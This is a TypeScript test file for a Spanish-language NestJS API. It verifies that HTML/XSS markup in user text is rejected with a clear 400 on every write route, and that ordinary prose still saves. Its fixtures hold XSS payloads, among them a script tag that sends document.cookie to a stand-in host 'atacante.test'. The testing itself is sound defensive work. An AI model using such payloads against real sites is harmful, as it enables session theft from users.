/**
 * #219 (VT-07): ningún texto de usuario con marcas HTML ejecutables se guarda,
 * por NINGUNA ruta de escritura, y el rechazo dice qué pasó y qué hacer.
 *
 * Medido sobre `origin/main` antes del arreglo:
 *
 *  - `PATCH /needs/:id` con `{"territory":"<img src=x onerror=…>"}` → 200 y la
 *    marca quedaba en la fila. El servicio sólo validaba `title` y
 *    `description`, y el PATCH no pasaba por ningún pipe.
 *  - `POST /needs` con esas marcas se bloqueaba, pero con **500
 *    VT_INTERNAL_ERROR**: `sanitize.pipe.ts` lanzaba `Error` y no
 *    `DomainError`. Un 500 no dice ni qué pasó ni qué hacer.
 *  - Desafíos, proyectos, hitos, entregables, riesgos, reuniones… no tenían
 *    ninguna validación: el pipe colgaba de UNA ruta.
 *
 * Cada caso comprueba las tres cosas que importan: 400 con
 * `VT_VALIDATION_FAILED`, un mensaje que dice qué hacer, y que la fila NO se
 * guardó (mirado en la base, no en la respuesta). El control del final
 * comprueba que la prosa normal —comillas, eñes, «<5 ha», «once = 11»— se
 * sigue guardando: una regla que rechaza texto legítimo es otro defecto.
 */
import "reflect-metadata";
import { escucharEnLoopback } from "./pruebas/escuchar";
import { describe, it, expect, beforeAll, afterAll } from "vitest";
import { Test } from "@nestjs/testing";
import type { INestApplication } from "@nestjs/common";
import { SessionService, closePool } from "@vt/auth";
import { AppModule } from "./app.module";
import { resolveOrProvisionIdentity } from "./db/identity.repository";
import { migradorConTenant, type MigradorConTenant } from "./pruebas/migrador-con-tenant";
import {
  MARIA_VT_IDENTITY,
  RODRIGO_VT_IDENTITY,
  MEMBERSHIP_MARIA_UNACH,
  MEMBERSHIP_RODRIGO_AGRICOLA,
  ORG_UNACH,
  ORG_AGRICOLA_LAS_VEGAS,
} from "./mocks/mock-corpus";

const URL_MIGRADOR = process.env.DATABASE_MIGRATION_URL!;
const SID_RODRIGO = "21900000-0000-4000-8000-00000000a001";
const SID_MARIA = "21900000-0000-4000-8000-00000000a002";
const RUN = `b219-${Date.now().toString(36)}`;

/** Los tres vectores de la issue, cada uno con una marca de corrida para buscarlo. */
const ATAQUES = {
  img: `<img src=x onerror=alert(1)> ${RUN}`,
  script: `<script>fetch('http://atacante.test?c='+document.cookie)</script> ${RUN}`,
  svg: `<svg onload=alert(1)> ${RUN}`,
} as const;

interface ErrorVT {
  error: { code: string; message: string; details?: Array<{ field?: string }> };
}

describe("#219: texto de usuario sin marcas ejecutables, en todas las rutas", () => {
  let app: INestApplication;
  let baseUrl: string;
  let agricola: MigradorConTenant;

  const necesidades: string[] = [];
  const desafios: string[] = [];
  const proyectos: string[] = [];

  const pedir = (ruta: string, sid: string, init: RequestInit = {}) =>
    fetch(`${baseUrl}/api/v1${ruta}`, {
      ...init,
      headers: {
        cookie: `vt_sid=${sid}`,
        "content-type": "application/json",
        ...(init.headers ?? {}),
      },
    });

  const enviar = (metodo: string, ruta: string, sid: string, cuerpo: unknown) =>
    pedir(ruta, sid, { method: metodo, body: JSON.stringify(cuerpo) });

  /** 400, código estable y un mensaje que dice qué pasó y qué hacer. */
  const esRechazo = async (res: Response, campo: string) => {
    const texto = await res.text();
    expect(res.status, `esperaba 400 y llegó ${res.status}: ${texto.slice(0, 200)}`).toBe(400);
    const cuerpo = JSON.parse(texto) as ErrorVT;
    expect(cuerpo.error.code).toBe("VT_VALIDATION_FAILED");
    expect(cuerpo.error.message).toContain(campo);
    expect(cuerpo.error.message).toContain("no se guardó nada");
    expect(cuerpo.error.message).toContain("Escríbelo como texto");
    // El mensaje no refleja la entrada: repetir el ataque en la respuesta es
    // darle un sitio donde pintarse.
    expect(cuerpo.error.message).not.toContain("onerror=alert");
  };

  /**
   * Cuántas filas de `tabla` tienen en alguna columna el patrón `aguja`.
   *
   * Por defecto, un `<` seguido más adelante de la marca de esta corrida: todos
   * los ataques empiezan por `<` y las filas limpias que crea el propio archivo
   * (`${RUN} necesidad limpia`) no lo llevan. Buscar sólo la marca de corrida
   * contaba esas filas limpias y dependía del orden de las pruebas.
   */
  const filasConMarca = async (
    org: string,
    tabla: string,
    columnas: string[],
    aguja = `%<%${RUN}%`,
  ) => {
    const donde = columnas.map((c) => `${c} LIKE $1`).join(" OR ");
    const r = await agricola.comoOrg<{ n: string }>(
      org,
      `SELECT count(*)::text AS n FROM ${tabla} WHERE ${donde}`,
      [aguja],
    );
    return Number(r.rows[0]!.n);
  };

  const crearNecesidad = async (over: Record<string, unknown> = {}) => {
    const res = await enviar("POST", "/needs", SID_RODRIGO, {
      title: `${RUN} necesidad limpia`,
      description: "texto de origen",
      // Calidad en origen (17-12-2026): la empresa registra con comuna del catálogo y sector.
      communeCut: "16301",
      sectorCode: "salud",
      ...over,
    });
    expect(res.status, "el fixture tiene que poder crear su necesidad").toBe(201);
    const n = (await res.json()) as { id: string; title: string; description: string; territory: string | null };
    necesidades.push(n.id);
    return n;
  };

  const crearProyecto = async () => {
    const res = await enviar("POST", "/projects", SID_MARIA, { title: `${RUN} proyecto limpio` });
    expect(res.status).toBe(201);
    const p = (await res.json()) as { id: string };
    proyectos.push(p.id);
    return p;
  };

  beforeAll(async () => {
    agricola = migradorConTenant(ORG_AGRICOLA_LAS_VEGAS, URL_MIGRADOR);
    const moduleRef = await Test.createTestingModule({ imports: [AppModule] }).compile();
    app = moduleRef.createNestApplication();
    app.setGlobalPrefix("api/v1");
    await app.init();
    baseUrl = await escucharEnLoopback(app);

    const svc = app.get(SessionService);
    await svc.registerFixture(SID_RODRIGO, {
      identityId: RODRIGO_VT_IDENTITY,
      displayName: "Rodrigo Pérez",
      organizationId: ORG_AGRICOLA_LAS_VEGAS,
      membershipId: MEMBERSHIP_RODRIGO_AGRICOLA,
      role: "representante_empresarial",
    });
    await svc.registerFixture(SID_MARIA, {
      identityId: MARIA_VT_IDENTITY,
      displayName: "María Fuentes",
      organizationId: ORG_UNACH,
      membershipId: MEMBERSHIP_MARIA_UNACH,
      role: "gestor_institucional",
    });
  });

  afterAll(async () => {
    try {
      // Lo que se haya colado —sin el arreglo, el PATCH guarda— también se limpia.
      const n = await agricola.comoOrg<{ id: string }>(
        ORG_AGRICOLA_LAS_VEGAS,
        `SELECT id FROM need WHERE title LIKE $1 OR description LIKE $1 OR territory LIKE $1`,
        [`%${RUN}%`],
      );
      const c = await agricola.comoOrg<{ id: string }>(
        ORG_AGRICOLA_LAS_VEGAS,
        `SELECT id FROM challenge WHERE title LIKE $1 OR objective LIKE $1 OR scope LIKE $1 OR need_id = ANY($2::uuid[])`,
        [`%${RUN}%`, necesidades],
      );
      const idsNecesidad = [...new Set([...necesidades, ...n.rows.map((f) => f.id)])];
      const idsDesafio = [...new Set([...desafios, ...c.rows.map((f) => f.id)])];
      const org = ORG_AGRICOLA_LAS_VEGAS;
      await agricola.comoOrg(org, `DELETE FROM audit_event WHERE subject_id = ANY($1::uuid[])`, [
        [...idsNecesidad, ...idsDesafio],
      ]);
      await agricola.comoOrg(org, `DELETE FROM file_asset WHERE need_id = ANY($1::uuid[])`, [idsNecesidad]);
      await agricola.comoOrg(org, `DELETE FROM challenge WHERE id = ANY($1::uuid[])`, [idsDesafio]);
      await agricola.comoOrg(org, `DELETE FROM need WHERE id = ANY($1::uuid[])`, [idsNecesidad]);

      const p = await agricola.comoOrg<{ id: string }>(
        ORG_UNACH,
        `SELECT id FROM project WHERE title LIKE $1`,
        [`%${RUN}%`],
      );
      const idsProyecto = [...new Set([...proyectos, ...p.rows.map((f) => f.id)])];
      await agricola.comoOrg(ORG_UNACH, `DELETE FROM project WHERE id = ANY($1::uuid[])`, [idsProyecto]);
      await agricola.comoOrg(ORG_UNACH, `DELETE FROM meeting WHERE title LIKE $1`, [`%${RUN}%`]);
    } finally {
      await agricola.end();
      await app.close();
      await closePool();
    }
  });

  // ── necesidades ──────────────────────────────────────────────────────────

  describe("necesidades", () => {
    for (const [nombre, ataque] of Object.entries(ATAQUES)) {
      it(`POST /needs con ${nombre} en el título → 400, sin fila`, async () => {
        const res = await enviar("POST", "/needs", SID_RODRIGO, { title: ataque, description: "x" });
        await esRechazo(res, "título");
        expect(await filasConMarca(ORG_AGRICOLA_LAS_VEGAS, "need", ["title"])).toBe(0);
      });
    }

    it("POST /needs con marcas en la descripción o el territorio → 400, sin fila", async () => {
      await esRechazo(
        await enviar("POST", "/needs", SID_RODRIGO, { title: `${RUN} t`, description: ATAQUES.script }),
        "descripción",
      );
      await esRechazo(
        await enviar("POST", "/needs", SID_RODRIGO, { title: `${RUN} t2`, territory: ATAQUES.img }),
        "territorio",
      );
      expect(
        await filasConMarca(ORG_AGRICOLA_LAS_VEGAS, "need", ["title", "description", "territory"]),
      ).toBe(0);
    });

    for (const [campo, etiqueta] of [
      ["territory", "territorio"],
      ["title", "título"],
      ["description", "descripción"],
    ] as const) {
      it(`PATCH /needs/:id con <img onerror> en ${campo} → 400 y la fila no cambia`, async () => {
        const n = await crearNecesidad({ territory: "San Carlos" });
        const res = await enviar("PATCH", `/needs/${n.id}`, SID_RODRIGO, { [campo]: ATAQUES.img });
        await esRechazo(res, etiqueta);
        const fila = (
          await agricola.comoOrg<{ title: string; description: string; territory: string | null; version: number }>(
            ORG_AGRICOLA_LAS_VEGAS,
            `SELECT title, description, territory, version FROM need WHERE id = $1`,
            [n.id],
          )
        ).rows[0]!;
        expect(fila.territory).toBe("San Carlos");
        expect(fila.title).toBe(n.title);
        expect(fila.description).toBe(n.description);
      });
    }

    it("apply-suggestion con marcas en finalText → 400 (el texto final lo escribe la persona)", async () => {
      const n = await crearNecesidad();
      const res = await enviar("POST", `/needs/${n.id}/actions/apply-suggestion`, SID_RODRIGO, {
        suggestionId: "cualquiera",
        finalText: ATAQUES.svg,
        disposition: "applied_edited",
      });
      await esRechazo(res, "texto final");
      expect(await filasConMarca(ORG_AGRICOLA_LAS_VEGAS, "need", ["description"])).toBe(0);
    });

    it("convertir en desafío con marcas en objetivo → 400, ni desafío ni necesidad convertida", async () => {
      const n = await crearNecesidad();
      const res = await enviar("POST", `/needs/${n.id}/actions/convert`, SID_RODRIGO, {
        title: `${RUN} desafío`,
        objective: ATAQUES.script,
      });
      await esRechazo(res, "objetivo");
      expect(await filasConMarca(ORG_AGRICOLA_LAS_VEGAS, "challenge", ["title", "objective"])).toBe(0);
      const estado = await agricola.comoOrg<{ status: string }>(
        ORG_AGRICOLA_LAS_VEGAS,
        `SELECT status FROM need WHERE id = $1`,
        [n.id],
      );
      expect(estado.rows[0]!.status).toBe("draft");
    });

    it("adjunto multipart con marcas en el nombre del archivo → 400, sin archivo", async () => {
      const n = await crearNecesidad();
      const form = new FormData();
      form.append(
        "file",
        new Blob([new Uint8Array(Buffer.from("contenido", "utf8"))], { type: "text/plain" }),
        `<img src=x onerror=alert(1)>${RUN}.txt`,
      );
      const res = await fetch(`${baseUrl}/api/v1/needs/${n.id}/documents`, {
        method: "POST",
        headers: { cookie: `vt_sid=${SID_RODRIGO}` },
        body: form,
      });
      await esRechazo(res, "nombre del archivo");
      expect(await filasConMarca(ORG_AGRICOLA_LAS_VEGAS, "file_asset", ["file_name"])).toBe(0);
    });
  });

  // ── desafíos ─────────────────────────────────────────────────────────────

  describe("desafíos", () => {
    it("POST /challenges con <svg onload> en el título → 400, sin fila", async () => {
      const res = await enviar("POST", "/challenges", SID_RODRIGO, { title: ATAQUES.svg });
      await esRechazo(res, "título");
      expect(await filasConMarca(ORG_AGRICOLA_LAS_VEGAS, "challenge", ["title"])).toBe(0);
    });

    it("PATCH /challenges/:id con <script> en el alcance → 400 y la fila no cambia", async () => {
      const creado = await enviar("POST", "/challenges", SID_RODRIGO, { title: `${RUN} desafío limpio` });
      expect(creado.status).toBe(201);
      const d = (await creado.json()) as { id: string };
      desafios.push(d.id);
      const res = await enviar("PATCH", `/challenges/${d.id}`, SID_RODRIGO, { scope: ATAQUES.script });
      await esRechazo(res, "alcance");
      const fila = await agricola.comoOrg<{ scope: string | null }>(
        ORG_AGRICOLA_LAS_VEGAS,
        `SELECT scope FROM challenge WHERE id = $1`,
        [d.id],
      );
      expect(fila.rows[0]!.scope).toBeNull();
    });
  });

  // ── proyectos: hitos, entregables y riesgos ──────────────────────────────

  describe("proyectos", () => {
    it("POST /projects con <img onerror> en el resumen → 400, sin fila", async () => {
      const res = await enviar("POST", "/projects", SID_MARIA, {
        title: `${RUN} proyecto`,
        summary: ATAQUES.img,
      });
      await esRechazo(res, "resumen");
      expect(await filasConMarca(ORG_UNACH, "project", ["title", "summary"])).toBe(0);
    });

    it("hito con <svg onload> en el título → 400, sin hito", async () => {
      const p = await crearProyecto();
      const res = await enviar("POST", `/projects/${p.id}/milestones`, SID_MARIA, {
        title: ATAQUES.svg,
        plannedOn: "2026-12-01",
      });
      await esRechazo(res, "título");
      expect(await filasConMarca(ORG_UNACH, "milestone", ["title"])).toBe(0);
    });

    it("entregable con <script> en la descripción → 400, sin entregable", async () => {
      const p = await crearProyecto();
      const res = await enviar("POST", `/projects/${p.id}/deliverables`, SID_MARIA, {
        title: `${RUN} entregable`,
        description: ATAQUES.script,
      });
      await esRechazo(res, "descripción");
      expect(await filasConMarca(ORG_UNACH, "deliverable", ["title", "description"])).toBe(0);
    });

    it("riesgo con <img onerror> en la mitigación → 400, sin riesgo", async () => {
      const p = await crearProyecto();
      const res = await enviar("POST", `/projects/${p.id}/risks`, SID_MARIA, {
        description: `${RUN} riesgo`,
        likelihood: "media",
        impact: "alto",
        mitigation: ATAQUES.img,
      });
      await esRechazo(res, "mitigación");
      expect(await filasConMarca(ORG_UNACH, "project_risk", ["description", "mitigation"])).toBe(0);
    });
  });

  // ── cualquier otra ruta: la regla es global, no una lista ────────────────

  it("una ruta de otro módulo (POST /meetings) también rechaza: la regla no es por ruta", async () => {
    const res = await enviar("POST", "/meetings", SID_MARIA, {
      title: ATAQUES.svg,
      heldAt: "2026-09-01T15:00:00.000Z",
    });
    await esRechazo(res, "título");
    expect(await filasConMarca(ORG_UNACH, "meeting", ["title"])).toBe(0);
  });

  // ── iteración 2: lo que QA CONTRA rompió sobre dd01932 ───────────────────

  describe("QA CONTRA (dd01932)", () => {
    /** 400 VT_VALIDATION_FAILED y, si se da, el campo en `details`. */
    const es400 = async (res: Response, campo?: string) => {
      const texto = await res.text();
      expect(res.status, `esperaba 400 y llegó ${res.status}: ${texto.slice(0, 200)}`).toBe(400);
      const cuerpo = JSON.parse(texto) as ErrorVT;
      expect(cuerpo.error.code).toBe("VT_VALIDATION_FAILED");
      expect(cuerpo.error.message).toContain("no se guardó nada");
      if (campo) expect(cuerpo.error.details?.[0]?.field).toBe(campo);
      return cuerpo;
    };

    it("«java<TAB>script:» en el título → 400 (antes 201)", async () => {
      await es400(
        await enviar("POST", "/needs", SID_RODRIGO, { title: `java\tscript:alert(1)//${RUN}` }),
        "title",
      );
      expect(
        await filasConMarca(ORG_AGRICOLA_LAS_VEGAS, "need", ["title"], `%script:%${RUN}%`),
      ).toBe(0);
    });

    it("30.000 listas anidadas (60 KB) → 400 y no 500, en /needs y en otra ruta", async () => {
      const hondo = "[".repeat(30000) + "]".repeat(30000);
      const cuerpo = `{"title":"${RUN} hondo","z":${hondo}}`;
      for (const [ruta, sid] of [
        ["/needs", SID_RODRIGO],
        ["/meetings", SID_MARIA],
      ] as const) {
        const res = await pedir(ruta, sid, { method: "POST", body: cuerpo });
        const c = await es400(res);
        expect(c.error.message).toContain("anidados");
      }
      expect(
        await filasConMarca(ORG_AGRICOLA_LAS_VEGAS, "need", ["title"], `%${RUN} hondo%`),
      ).toBe(0);
    });

    it("U+0000 en el título → 400 con su propio mensaje (antes 500)", async () => {
      const c = await es400(
        await enviar("POST", "/needs", SID_RODRIGO, { title: `${RUN} a\u0000b` }),
        "title",
      );
      expect(c.error.message).toContain("carácter nulo");
    });

    it("título como lista → 400 y sin fila (antes se guardaba como literal de arreglo)", async () => {
      await es400(
        await enviar("POST", "/needs", SID_RODRIGO, { title: [`${RUN} <`, "img src=x>"] }),
        "title",
      );
      await es400(
        await enviar("POST", "/challenges", SID_RODRIGO, { title: [`${RUN} a`, "b"] }),
        "title",
      );
      await es400(
        await enviar("POST", `/projects/${(await crearProyecto()).id}/milestones`, SID_MARIA, {
          title: [`${RUN} a`, "b"],
          plannedOn: "2026-12-01",
        }),
        "title",
      );
      // Sin el arreglo, `pg` guarda la lista como literal de arreglo: `{"… <","img src=x>"}`.
      const literal = `%{%${RUN}%`;
      expect(await filasConMarca(ORG_AGRICOLA_LAS_VEGAS, "need", ["title"], literal)).toBe(0);
      expect(await filasConMarca(ORG_AGRICOLA_LAS_VEGAS, "challenge", ["title"], literal)).toBe(0);
      expect(await filasConMarca(ORG_UNACH, "milestone", ["title"], `%${RUN} a%`)).toBe(0);
    });

    it("el claim `name` con marcas NO llega a person.full_name: se guarda el respaldo", async () => {
      const previo = process.env.AUTH_ALLOW_JIT_PROVISIONING;
      process.env.AUTH_ALLOW_JIT_PROVISIONING = "true";
      const subject = `${RUN}-jit`;
      let personId: string | undefined;
      try {
        const nueva = await resolveOrProvisionIdentity(`google-oauth2|${subject}`, {
          email: `${subject}@invalid.test`,
          name: "<img src=x onerror=alert(1)>",
          emailVerified: true,
        });
        personId = nueva?.personId;
        expect(nueva?.displayName).toBe("Cuenta vinculada");
        const fila = await agricola.sinTenant<{ full_name: string }>(
          `SELECT full_name FROM person WHERE id = $1`,
          [personId],
        );
        expect(fila.rows[0]?.full_name).toBe("Cuenta vinculada");
      } finally {
        await agricola.sinTenant(
          `DELETE FROM authentication_identity WHERE provider = 'google-oauth2' AND subject = $1`,
          [subject],
        );
        if (personId) {
          await agricola.sinTenant(`DELETE FROM vt_identity WHERE person_id = $1`, [personId]);
          await agricola.sinTenant(`DELETE FROM person WHERE id = $1`, [personId]);
        }
        if (previo === undefined) delete process.env.AUTH_ALLOW_JIT_PROVISIONING;
        else process.env.AUTH_ALLOW_JIT_PROVISIONING = previo;
      }
    });

    it("CONTROL: lo que dd01932 rechazaba y es prosa se guarda", async () => {
      for (const titulo of [
        `${RUN} Curso de JavaScript: fundamentos`,
        `${RUN} Data: text/html no aplica`,
        `${RUN} modalidad online = 30%`,
        `${RUN} Contacto: Juan Pérez <juan@ubb.cl>`,
        `${RUN} Ver <https://www.gore.cl>`,
      ]) {
        const n = await crearNecesidad({ title: titulo });
        expect(n.title).toBe(titulo);
      }
    });
  });

  // ── control: la prosa se sigue guardando ─────────────────────────────────

  it("CONTROL: prosa con comillas, eñes, «<5 ha» y «once = 11» se guarda por POST y por PATCH", async () => {
    const titulo = `${RUN} Riego en «Ñuble», O'Higgins y "San Carlos"`;
    const descripcion =
      "Superficie <5 ha y >3 ha; si a < b, once = 11 personas; el script de riego corre a las 20:00 & se revisa.";
    const n = await crearNecesidad({ title: titulo, description: descripcion, communeCut: "16303" });
    expect(n.title).toBe(titulo);
    expect(n.description).toBe(descripcion);
    expect(n.territory).toBe("Ñiquén");

    const res = await enviar("PATCH", `/needs/${n.id}`, SID_RODRIGO, {
      territory: "O'Higgins",
      description: `${descripcion} Revisado.`,
    });
    expect(res.status).toBe(200);
    const fila = (
      await agricola.comoOrg<{ territory: string; description: string }>(
        ORG_AGRICOLA_LAS_VEGAS,
        `SELECT territory, description FROM need WHERE id = $1`,
        [n.id],
      )
    ).rows[0]!;
    expect(fila.territory).toBe("O'Higgins");
    expect(fila.description).toBe(`${descripcion} Revisado.`);

    const p = await crearProyecto();
    const hito = await enviar("POST", `/projects/${p.id}/milestones`, SID_MARIA, {
      title: "Entrega «final» del piloto en Chillán",
      plannedOn: "2026-12-01",
    });
    expect(hito.status).toBe(201);
  });
});
